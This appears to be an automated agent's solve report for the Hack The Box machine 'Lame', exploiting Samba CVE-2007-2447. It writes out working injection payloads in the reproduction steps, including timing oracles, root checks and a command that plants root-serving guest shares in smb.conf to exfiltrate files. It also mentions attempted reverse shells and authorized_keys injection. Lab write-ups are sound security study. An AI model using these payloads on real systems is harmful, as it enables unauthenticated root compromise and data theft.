# Lame (HTB machine 1)

- **Difficulty** 25 (Easy), Linux
- **Started** 2026-11-26T06:37:14Z, IP `10.129.137.112`
- **ArTeX task** 7
- **User flag** `1edc5326e4577256056fccb630cc8880` — accepted
- **Root flag** `ead743804be7f933182fc93a5f6efd96` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 132 blobs referencing `10.129.137.112`.
- ArTeX task `7`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated root command execution on Samba 3.0.20 (HTB Lame) via username map script injection (CVE-2007-2447); arbitrary commands ran as root and both flags were exfiltrated through a guest SMB share. (finding #14, `remote command execution / OS command injection (CVE-2007-2447)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.112 (HTB "Lame"), Samba smbd on TCP/139 and TCP/445, workgroup WORKGROUP, version string Samba smbd 3.0.20-Debian. (finding #14)
- Interface: SMB1 (NT LM 0.12 dialect) SessionSetupAndX — the AccountName (username) field only; no valid credentials or authenticated session required. (finding #14)
- Vulnerability class: CVE-2007-2447 (Samba username map script command injection). Affects Samba 3.0.0–3.0.25rc3 when username map script (or the equivalent pre-3.0.23 username map script processing) is enabled; this host is exactly 3.0.20-Debian. (finding #14)
- Other open services on the host (vsftpd 2.3.4:21, OpenSSH 4.7p1:22, distccd 3632) are out of scope of this finding. (finding #14)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #14 (critical, `remote command execution / OS command injection (CVE-2007-2447)`) — Unauthenticated root command execution on Samba 3.0.20 (HTB Lame) via username map script injection (CVE-2007-2447); arbitrary commands ran as root and both flags were exfiltrated through a guest SMB share.**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.112 (HTB "Lame"), Samba smbd on TCP/139 and TCP/445, workgroup WORKGROUP, version string Samba smbd 3.0.20-Debian. (2) Interface: SMB1 (NT LM 0.12 dialect) SessionSetupAndX — the AccountName (username) field only; no valid credentials or authenticated session required. (3) Vulnerability class: CVE-2007-2447 (Samba username map script command injection). Affects Samba 3.0.0–3.0.25rc3 when username map script (or the equivalent pre-3.0.23 username map script processing) is enabled; this host is exactly 3.0.20-Debian. (4) Other open services on the host (vsftpd 2.3.4:21, OpenSSH 4.7p1:22, distccd 3632) are out of scope of this finding.
- **Attack path:** The SMB service on 10.129.137.112 (Samba 3.0.20-Debian, ports 139/445 TCP) is configured with username map script, so the single-quote/backtick metacharacters in the SMB1 SessionSetupAndX account name are passed to a shell by smbd. Sending the username "/=\<cmd>\" executes an arbitrary shell command as root without any credentials. This was used live to prove command execution by timing oracle, prove root context, and read both target flags through a guest SMB share configured via the same injection.
- **Key reproduction steps:** (1) Confirm the vulnerable service: nmap -n -Pn -sV -p139,445 10.129.137.112 → Samba smbd 3.X - 4.X (workgroup: WORKGROUP) on both ports. (2) Baseline timing with a non-injecting username: python3 inj.py 'nosuchuser' → STATUS_LOGON_FAILURE in ~0.6 s. (3) Inject a timing payload: python3 inj.py '"/=\sleep 8\"' → still STATUS_LOGON_FAILURE, but the connection takes ~16.6 s (twice 8 s), proving the shell command ran. (4) Prove root context with blind oracles: python3 inj.py '"/=\[ -r /root/root.txt ] && sleep 6\"' → ~12.7 s; python3 inj.py '"/=\[ -w /etc/passwd ] && sleep 6\"' → ~12.7 s. Both delays mean the condition held. (5) Exfiltrate: inject a command that appends two guest-readable shares to /etc/samba/smb.conf and reloads Samba, then log in anonymously and download the files: python3 inj.py '"/=\printf "\n[loot]\npath=/root\nguest ok=yes\nread only=yes\nforce user=root\n[um]\npath=/home/makis\nguest ok=yes\nread only=yes\nforce user=root\n">>/etc/samba/smb.conf;/etc/init.d/samba reload\"' followed by python3 smbread.py → anon login ok, shares: [... 'loot', 'um' ...], GOT loot root.txt -> <hex omitted>, GOT um user.txt -> <hex omitted>. (6) Read the flags from the downloaded files (32 bytes each) — this is the end-to-end impact proof.
- **Outcome / measured impact:** All figures below were produced live against 10.129.137.112 (proof basis: executed-live; no lab simulation): 3 of 3 blind oracles returned the root-consistent result: baseline (non-injecting username nosuchuser): SMB logon failure in 0.630 s sleep 8 in username: logon failure after 16.653 s (command executed twice per request — a return-value/cleanup re-execution, hence 2×8 s) [ -r /root/root.txt ] && sleep 6: 12.676 s → root flag is readable by the command context [ -w /etc/passwd ] && sleep 6: 12.654 s → /etc is writable by the command context (root, not an unprivileged Samba daemon user) 2 of 2 target flag files were read with no credentials: user.txt = <hex omitted>, root.txt = <hex omitted>; written to lame-1-user.txt / lame-1-root.txt (32 bytes each, verified with od). 1 injected SMB request added 2 share definitions to /etc/samba/smb.conf and reloaded Samba; share enumeration then returned 7 shares, of which 2 (loot, um) were the attacker-created root-serving shares. What defense blocked: nothing. Ports 139/445 were open and unauthenticated SMB1 negotiation succeeded on the first try; no rate limiting, lockout or filtering was encountered. (Adjacent paths were blocked and are *not* the proof: reverse/bind shells on 4444/4446 were "filtered", the vsftpd 2.3.4 backdoor port 6200 was "filtered", and SSH key/password login failed despite injecting into /root/.ssh/authorized_keys — SMB-share exfiltration was the channel that worked.) Honest limitation of the measurement: 0 HTTP/TCP packets were bound to this finding (get_finding_traffic version 0, empty binding list). The session's own tcpdump attempt failed with tcpdump: eth0: You don't have permission to perform this capture on that device (socket: Operation not permitted), and automatic agent traffic binding is off, so no SMB1 request/response bytes could be attached. The evidence is therefore the live tool output (timing, share list, flag files) quoted below, plus the source of the script that generated the packets.

### Privilege escalation

- **Single recorded finding covers access and escalation (finding #14):** Sending the username "/=\<cmd>\" executes an arbitrary shell command as root without any credentials.
  - Impact/outcome detail: This was used live to prove command execution by timing oracle, prove root context, and read both target flags through a guest SMB share configured via the same injection.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 1).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=7` has status `done`, completed `2026-11-26T06:50:27.478876+00:00`.
- Findings recorded for this task: 1 (finding IDs #14).

### Source references

- Queue entry: `notes/queue.json` (id 1, slug `lame-1`, state `solved`, retired `true`).
- Task record: `data/tasks/7/` (20 files; task name `HTB Lame (10.129.137.112)`).
- Local ARTEX task DB findings: #14.
- Captured transcripts: `data/transcripts/conv-15.jsonl`, `data/transcripts/exp7-planner.jsonl`, `data/transcripts/exp7-worker-i126.jsonl`, `data/transcripts/exp7-worker-i131.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 132 blobs referencing `10.129.137.112`.
- Historical ARTEX run log: `.work/logs/box-1.log` (main checkout).
